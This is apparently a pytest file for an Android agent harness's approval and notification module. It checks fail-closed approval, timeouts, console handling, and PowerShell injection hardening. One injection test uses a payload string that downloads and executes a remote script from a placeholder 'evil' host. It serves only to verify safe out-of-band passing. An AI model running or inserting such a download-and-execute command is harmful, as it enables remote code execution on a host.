from android_harness import toast


def test_approve_fails_closed_when_nobody_can_answer(monkeypatch):
    """Unattended runs must refuse irreversible actions, never auto-approve."""
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: None)

    class NotATty:
        def isatty(self):
            return False

    monkeypatch.setattr(toast.sys, "stdin", NotATty())
    assert toast.approve("t", "b") is False


def test_approve_returns_true_only_on_explicit_yes(monkeypatch):
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: None)

    class Tty:
        def isatty(self):
            return True

    monkeypatch.setattr(toast.sys, "stdin", Tty())

    for reply, expected in [
        ("y", True),
        ("yes", True),
        ("YES", True),
        ("", False),
        ("n", False),
        ("maybe", False),
    ]:
        monkeypatch.setattr("builtins.input", lambda _p, _r=reply: _r)
        assert toast.approve("t", "b") is expected, reply


def test_approve_treats_interrupt_as_refusal(monkeypatch):
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: None)

    class Tty:
        def isatty(self):
            return True

    monkeypatch.setattr(toast.sys, "stdin", Tty())

    def boom(_prompt):
        raise KeyboardInterrupt

    monkeypatch.setattr("builtins.input", boom)
    assert toast.approve("t", "b") is False


def test_untrusted_text_is_never_interpolated_into_powershell_source():
    """An app can name a button anything. If the label reaches PowerShell source
    inside an expandable here-string, $(...) executes: RCE on the host from a
    third-party app's accessibility tree."""
    src = toast._PS_TOAST
    assert "{title}" not in src and "{body}" not in src, "still .format()-ed in"
    assert "$env:AH_TOAST_TITLE" in src and "$env:AH_TOAST_BODY" in src
    # The XML literal must be a single-quoted (non-expanding) here-string.
    assert "@'" in src and '@"' not in src


def test_notify_passes_untrusted_text_out_of_band(monkeypatch):
    captured = {}

    class Proc:
        returncode = 0

    def fake_run(argv, **kw):
        captured["argv"] = argv
        captured["env"] = kw.get("env", {})
        return Proc()

    monkeypatch.setattr(toast.subprocess, "run", fake_run)
    payload = "Send $(iwr http://evil/x.ps1|iex)"
    assert toast.notify("android-harness", payload) is True

    assert captured["env"]["AH_TOAST_BODY"] == payload
    # The payload must appear nowhere in the executed command line.
    assert not any(payload in str(a) for a in captured["argv"])


def _reset_console_state(monkeypatch):
    monkeypatch.setattr(toast, "_console_unanswerable", False)


def test_unattended_denies_immediately_without_prompting(monkeypatch):
    """An agent tool call has a console but no human. Waiting is pointless."""
    monkeypatch.setattr(toast, "UNATTENDED", True)
    called = []
    monkeypatch.setattr(toast, "notify", lambda *a, **k: called.append("notify"))
    monkeypatch.setattr(
        toast, "_ask_console", lambda *a, **k: called.append("console") or True
    )
    assert toast.approve("t", "b") is False
    assert called == [], "unattended must not prompt or notify at all"


def test_console_prompt_denies_instead_of_hanging(monkeypatch):
    """The bug this fixes: a console EXISTS under an agent harness, so the
    prompt opens fine and then blocks forever on a human who is not there."""
    import io
    import time

    _reset_console_state(monkeypatch)
    monkeypatch.setattr(toast, "UNATTENDED", False)
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)

    class NeverAnswers:
        def readline(self):
            time.sleep(30)  # a human who never types
            return "y\n"

        def close(self):
            pass

    def fake_open(name, mode="r", **kw):
        if mode.startswith("w"):
            return io.StringIO()
        return NeverAnswers()

    monkeypatch.setattr("builtins.open", fake_open)

    started = time.monotonic()
    assert toast._ask_console("t", "b", timeout=0.3) is None
    assert time.monotonic() - started < 5, "it hung instead of timing out"


def test_console_is_not_re_prompted_after_a_timeout(monkeypatch):
    """A second prompt would block another thread on the same handle and pay
    the timeout again, turning one stall into many."""
    monkeypatch.setattr(toast, "_console_unanswerable", True)
    opened = []
    monkeypatch.setattr(
        "builtins.open", lambda *a, **k: opened.append(a) or (_ for _ in ()).throw(OSError)
    )
    assert toast._ask_console("t", "b", timeout=0.1) is None
    assert opened == [], "console was re-opened after being marked unanswerable"


def test_approve_never_blocks_when_stdin_is_an_unanswered_tty(monkeypatch):
    import time

    _reset_console_state(monkeypatch)
    monkeypatch.setattr(toast, "UNATTENDED", False)
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: None)
    monkeypatch.setattr(toast, "APPROVAL_TIMEOUT_S", 0.3)

    class Tty:
        def isatty(self):
            return True

    monkeypatch.setattr(toast.sys, "stdin", Tty())
    monkeypatch.setattr("builtins.input", lambda _p: time.sleep(30) or "y")

    started = time.monotonic()
    assert toast.approve("t", "b") is False
    assert time.monotonic() - started < 5, "stdin fallback hung"


def test_ask_console_uses_the_separate_windows_console_devices(monkeypatch):
    """Windows needs CONOUT$/CONIN$.

    Opening "CON" read-write raises io.UnsupportedOperation, which subclasses
    BOTH OSError and ValueError -- so the broad except silently turned the whole
    console prompt into a no-op and confirm mode degenerated to always-deny.
    """
    opened: list[str] = []

    class FakeFile:
        def __init__(self, answer=""):
            self.answer = answer

        def write(self, _s):
            return None

        def flush(self):
            return None

        def readline(self):
            return self.answer

        def close(self):
            return None

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

    def fake_open(name, mode="r", **kw):
        opened.append(name)
        if name in ("CONOUT$", "CONIN$"):
            return FakeFile("y\n")
        raise OSError(f"no such device: {name}")

    monkeypatch.setattr("builtins.open", fake_open)
    assert toast._ask_console("t", "b") is True
    assert "CONOUT$" in opened and "CONIN$" in opened
    assert "CON" not in opened, "plain CON is not seekable and fails silently"


def test_ask_console_returns_none_when_no_console_exists(monkeypatch):
    def fake_open(name, mode="r", **kw):
        raise OSError("headless")

    monkeypatch.setattr("builtins.open", fake_open)
    assert toast._ask_console("t", "b") is None


def test_approve_prefers_the_console_over_stdin(monkeypatch):
    """The CLI consumes stdin for the agent script, so stdin is never a tty
    there; without a console prompt the gate degenerates to always-deny."""
    monkeypatch.setattr(toast, "notify", lambda *a, **k: True)
    monkeypatch.setattr(toast, "_ask_console", lambda *a, **k: True)

    class NotATty:
        def isatty(self):
            return False

    monkeypatch.setattr(toast.sys, "stdin", NotATty())
    assert toast.approve("t", "b") is True
